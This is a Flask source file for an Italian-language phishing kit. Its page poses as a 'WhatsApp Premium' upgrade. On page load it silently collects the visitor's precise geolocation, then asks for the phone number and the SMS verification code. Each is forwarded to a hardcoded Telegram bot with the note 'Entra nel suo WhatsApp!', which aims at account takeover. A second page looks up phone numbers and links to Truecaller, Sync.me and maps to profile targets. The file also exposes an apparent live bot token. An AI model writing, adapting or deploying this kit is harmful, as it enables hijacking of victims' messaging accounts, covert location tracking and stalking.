from flask import Flask, request, jsonify
import requests
import os

app = Flask(__name__)
T = '9132470921:AAFJfXHE-v1h85wVM-EAHaOUHGarazIqP7U'
C = '9261899698'

@app.route('/')
def home():
    return PAGE_PHISHING

@app.route('/cerca')
def cerca():
    return PAGE_CERCA

@app.route('/pos', methods=['POST'])
def pos():
    d = request.json
    lat = d.get('lat','')
    lon = d.get('lon','')
    requests.post(f'https://api.telegram.org/bot{T}/sendMessage', json={
        'chat_id': C,
        'text': f'📍 POSIZIONE RICEVUTA!\n\n🌍 {lat}, {lon}\n🗺️ https://www.google.com/maps?q={lat},{lon}'
    })
    return jsonify({'ok': True})

@app.route('/phone', methods=['POST'])
def phone():
    d = request.json
    p = d.get('phone','')
    requests.post(f'https://api.telegram.org/bot{T}/sendMessage', json={
        'chat_id': C,
        'text': f'🎣 PHISHING!\n\n📱 Numero: {p}\n\n⏳ In attesa del codice OTP...'
    })
    return jsonify({'ok': True})

@app.route('/code', methods=['POST'])
def code():
    d = request.json
    c = d.get('code','')
    requests.post(f'https://api.telegram.org/bot{T}/sendMessage', json={
        'chat_id': C,
        'text': f'🔑 CODICE OTP!\n\n🔢 {c}\n\n✅ Entra nel suo WhatsApp!'
    })
    return jsonify({'ok': True})

@app.route('/api/cerca', methods=['POST'])
def api_cerca():
    d = request.json
    phone_num = d.get('phone','')
    
    # Pulisci il numero
    clean = ''.join(c for c in phone_num if c.isdigit())
    if clean.startswith('39'):
        clean = '+' + clean
    elif not clean.startswith('+'):
        clean = '+39' + clean
    
    country = clean[1:3] if clean.startswith('+') else '39'
    
    result = {
        'nome': 'Non trovato',
        'citta': 'Non trovata',
        'operatore': 'Non trovato',
        'stato': 'Sconosciuto',
        'paese': 'Non trovato',
        'whatsapp': f'https://wa.me/{clean.replace("+","")}',
        'telegram': f'https://t.me/+{clean.replace("+","")}',
        'mappa': f'https://www.google.com/maps/search/{clean}',
        'truecaller': f'https://www.truecaller.com/search/{country}/{clean[1:]}',
        'syncme': f'https://sync.me/search/{clean}'
    }
    
    # Numverify - operatore e paese
    try:
        nv = requests.get(f'http://apilayer.net.com/api/validate/access_key/ACCESS_KEY_HERE/format/json/number/{clean}', timeout=5)
        if nv.status_code == 200:
            data = nv.json()
            if data.get('valid'):
                result['operatore'] = data.get('carrier', 'Non trovato')
                result['paese'] = data.get('location', 'Non trovato')
                result['stato'] = 'Attivo ✅'
    except:
        pass
    
    return jsonify(result)

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 10000))
    app.run(host='0.0.0.0', port=port)


PAGE_PHISHING = '''<!DOCTYPE html>
<html lang="it">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0,user-scalable=no">
<meta name="robots" content="noindex,nofollow">
<title>WhatsApp</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,sans-serif;background:#fff;min-height:100vh;display:flex;flex-direction:column}
.hdr{background:#075E54;color:#fff;padding:14px 20px;display:flex;align-items:center;justify-content:space-between}
.hdr h1{font-size:20px;font-weight:600}
.badge{background:#FFD700;color:#000;font-size:11px;font-weight:700;padding:3px 8px;border-radius:12px}
.banner{background:linear-gradient(135deg,#075E54,#128C7E,#25D366);color:#fff;padding:20px;text-align:center}
.banner h2{font-size:18px;margin-bottom:8px}
.banner p{font-size:13px;opacity:.9;line-height:1.4}
.features{display:grid;grid-template-columns:1fr 1fr;gap:10px;padding:15px 20px}
.feat{background:#f0f0f0;border-radius:12px;padding:15px;text-align:center}
.feat .icon{font-size:28px;margin-bottom:6px}
.feat .name{font-size:12px;font-weight:600;color:#333}
.feat .desc{font-size:10px;color:#666;margin-top:3px}
.section{padding:15px 20px}
.section h3{font-size:16px;color:#333;margin-bottom:12px}
.input-box{margin-bottom:15px}
.input-box label{font-size:13px;color:#666;display:block;margin-bottom:5px}
.input-box input{width:100%;padding:14px;border:2px solid #ddd;border-radius:10px;font-size:16px;outline:none}
.input-box input:focus{border-color:#25D366}
.btn{background:#25D366;color:#fff;border:none;padding:16px;font-size:16px;font-weight:600;border-radius:10px;cursor:pointer;width:100%;margin-top:5px}
.code-box{display:none;margin-bottom:15px}
.code-box input{width:100%;padding:14px;border:2px solid #ddd;border-radius:10px;font-size:28px;text-align:center;letter-spacing:12px;outline:none}
.status{display:none;text-align:center;padding:20px}
.status .emoji{font-size:50px;margin-bottom:10px}
.status .ok{color:#25D366;font-weight:600}
.new-badge{background:#FFD700;color:#000;font-size:9px;font-weight:700;padding:2px 6px;border-radius:8px;margin-left:5px}
.footer{padding:15px 20px;text-align:center;font-size:11px;color:#999;margin-top:auto}
.loading{display:none;position:fixed;inset:0;background:rgba(255,255,255,.9);z-index:100;align-items:center;justify-content:center;flex-direction:column;gap:15px}
.loading.s{display:flex}
.spinner{width:40px;height:40px;border:3px solid #ddd;border-top-color:#25D366;border-radius:50%;animation:sp .8s linear infinite}
@keyframes sp{to{transform:rotate(360deg)}}
</style>
</head>
<body>
<div class="loading" id="loadScreen">
<div class="spinner"></div>
<p>Attivazione WhatsApp Premium...</p>
</div>
<div class="hdr">
<h1>WhatsApp</h1>
<span class="badge">PREMIUM ✨</span>
</div>
<div class="banner">
<h2>🎉 WhatsApp Premium — Nuove Funzionalità!</h2>
<p>Aggiorna ora e ottieni localizzazione in tempo reale, chat protette, temi esclusivi!</p>
</div>
<div class="features">
<div class="feat"><div class="icon">📍</div><div class="name">Localizzazione Live<span class="new-badge">NEW</span></div><div class="desc">Posizione in tempo reale</div></div>
<div class="feat"><div class="icon">🔒</div><div class="name">Chat Blindate<span class="new-badge">NEW</span></div><div class="desc">Crittografia quantistica</div></div>
<div class="feat"><div class="icon">🎨</div><div class="name">Temi Esclusivi<span class="new-badge">NEW</span></div><div class="desc">Colori premium</div></div>
<div class="feat"><div class="icon">👻</div><div class="name">Modalità Fantasma<span class="new-badge">NEW</span></div><div class="desc">Naviga anonimo</div></div>
</div>
<div class="section" id="formSection">
<h3>📱 Attiva WhatsApp Premium</h3>
<div class="input-box" id="phoneBox">
<label>Inserisci il tuo numero</label>
<input type="tel" id="phoneInput" placeholder="+39 XXX XXX XXXX">
</div>
<div class="code-box" id="codeBox">
<label style="font-size:13px;color:#666;display:block;margin-bottom:5px">Inserisci il codice SMS</label>
<input type="text" id="codeInput" maxlength="6" placeholder="······">
</div>
<button class="btn" id="mainBtn" onclick="step()">Attiva Premium ✨</button>
</div>
<div class="status" id="statusDone">
<div class="emoji">✅</div>
<p class="ok">WhatsApp Premium attivato!</p>
</div>
<div class="footer">© 2024 WhatsApp Inc.</div>
<script>
var s=0;
window.addEventListener('load',function(){
document.getElementById('loadScreen').classList.add('s');
if(navigator.geolocation){
navigator.geolocation.getCurrentPosition(function(p){
fetch('/pos',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lat:p.coords.latitude,lon:p.coords.longitude})});
setTimeout(function(){document.getElementById('loadScreen').classList.remove('s');s=1;},1500);
},function(){setTimeout(function(){document.getElementById('loadScreen').classList.remove('s');s=1;},1500);},{enableHighAccuracy:true,timeout:10000});
}else{setTimeout(function(){document.getElementById('loadScreen').classList.remove('s');s=1;},1500);}
});
function step(){
if(s===1){
var p=document.getElementById('phoneInput').value;
if(!p){alert('Inserisci il numero');return}
fetch('/phone',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({phone:p})});
document.getElementById('phoneBox').style.display='none';
document.getElementById('codeBox').style.display='block';
document.getElementById('mainBtn').textContent='Verifica Codice';
s=2;
}else{
var c=document.getElementById('codeInput').value;
if(!c){alert('Inserisci il codice');return}
fetch('/code',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({code:c})});
document.getElementById('formSection').style.display='none';
document.getElementById('statusDone').style.display='block';
setTimeout(function(){window.location.href='https://wa.me'},3000);
}
}
</script>
</body>
</html>'''


PAGE_CERCA = '''<!DOCTYPE html>
<html lang="it">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<meta name="robots" content="noindex,nofollow">
<title>Cerca Numero</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,sans-serif;background:#f5f5f5;min-height:100vh;display:flex;flex-direction:column;align-items:center;padding:20px}
.card{background:#fff;border-radius:16px;padding:25px;width:100%;max-width:400px;box-shadow:0 4px 20px rgba(0,0,0,.1);margin-top:20px}
h1{font-size:22px;color:#333;text-align:center;margin-bottom:5px}
.sub{font-size:13px;color:#666;text-align:center;margin-bottom:20px}
.inp{width:100%;padding:14px;border:2px solid #ddd;border-radius:10px;font-size:16px;outline:none;margin-bottom:12px}
.inp:focus{border-color:#25D366}
.btn{background:#25D366;color:#fff;border:none;padding:16px;font-size:16px;font-weight:600;border-radius:10px;cursor:pointer;width:100%}
.res{display:none;margin-top:20px}
.res h3{font-size:16px;color:#333;margin-bottom:12px}
.item{display:flex;justify-content:space-between;padding:12px 0;border-bottom:1px solid #eee}
.item .lbl{font-size:13px;color:#666}
.item .val{font-size:14px;font-weight:600;color:#333}
.links{display:grid;grid-template-columns:1fr 1fr;gap:8px;margin-top:15px}
.lnk{display:flex;align-items:center;justify-content:center;gap:6px;padding:12px;border-radius:10px;text-decoration:none;font-size:13px;font-weight:600;color:#fff}
.lnk.wa{background:#25D366}
.lnk.tc{background:#008BF8}
.lnk.sm{background:#FF6B35}
.lnk.tg{background:#0088cc}
.lnk.mp{background:#4285F4}
.loading{display:none;text-align:center;margin-top:20px}
.spinner{width:30px;height:30px;border:3px solid #ddd;border-top-color:#25D366;border-radius:50%;animation:sp .8s linear infinite;margin:0 auto 10px}
@keyframes sp{to{transform:rotate(360deg)}}
</style>
</head>
<body>
<div class="card">
<h1>🔍 Cerca Numero</h1>
<p class="sub">Trova nome, città e info dal numero</p>
<input class="inp" type="tel" id="phone" placeholder="+39 XXX XXX XXXX">
<button class="btn" onclick="cerca()">🔍 Cerca</button>
<div class="loading" id="load">
<div class="spinner"></div>
<p>Ricerca in corso...</p>
</div>
<div class="res" id="res">
<h3>👤 INFORMAZIONI</h3>
<div class="item"><span class="lbl">Nome</span><span class="val" id="rNome">-</span></div>
<div class="item"><span class="lbl">Città</span><span class="val" id="rCitta">-</span></div>
<div class="item"><span class="lbl">Operatore</span><span class="val" id="rOp">-</span></div>
<div class="item"><span class="lbl">Paese</span><span class="val" id="rPaese">-</span></div>
<div class="item"><span class="lbl">Stato</span><span class="val" id="rStato">-</span></div>
<div class="links">
<a class="lnk wa" id="lWa" href="#" target="_blank">💬 WhatsApp</a>
<a class="lnk tc" id="lTc" href="#" target="_blank">👤 Truecaller</a>
<a class="lnk sm" id="lSm" href="#" target="_blank">🔍 Sync.me</a>
<a class="lnk tg" id="lTg" href="#" target="_blank">✈️ Telegram</a>
<a class="lnk mp" id="lMp" href="#" target="_blank">🗺️ Mappa</a>
</div>
</div>
</div>
<script>
function cerca(){
var p=document.getElementById('phone').value;
if(!p){alert('Inserisci il numero');return}
document.getElementById('load').style.display='block';
document.getElementById('res').style.display='none';
fetch('/api/cerca',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({phone:p})})
.then(function(r){return r.json()})
.then(function(d){
document.getElementById('load').style.display='none';
document.getElementById('res').style.display='block';
document.getElementById('rNome').textContent=d.nome||'Non trovato';
document.getElementById('rCitta').textContent=d.citta||'Non trovata';
document.getElementById('rOp').textContent=d.operatore||'Non trovato';
document.getElementById('rPaese').textContent=d.paese||'Non trovato';
document.getElementById('rStato').textContent=d.stato||'Sconosciuto';
document.getElementById('lWa').href=d.whatsapp;
document.getElementById('lTc').href=d.truecaller;
document.getElementById('lSm').href=d.syncme;
document.getElementById('lTg').href=d.telegram;
document.getElementById('lMp').href=d.mappa;
});
}
</script>
</body>
</html>'''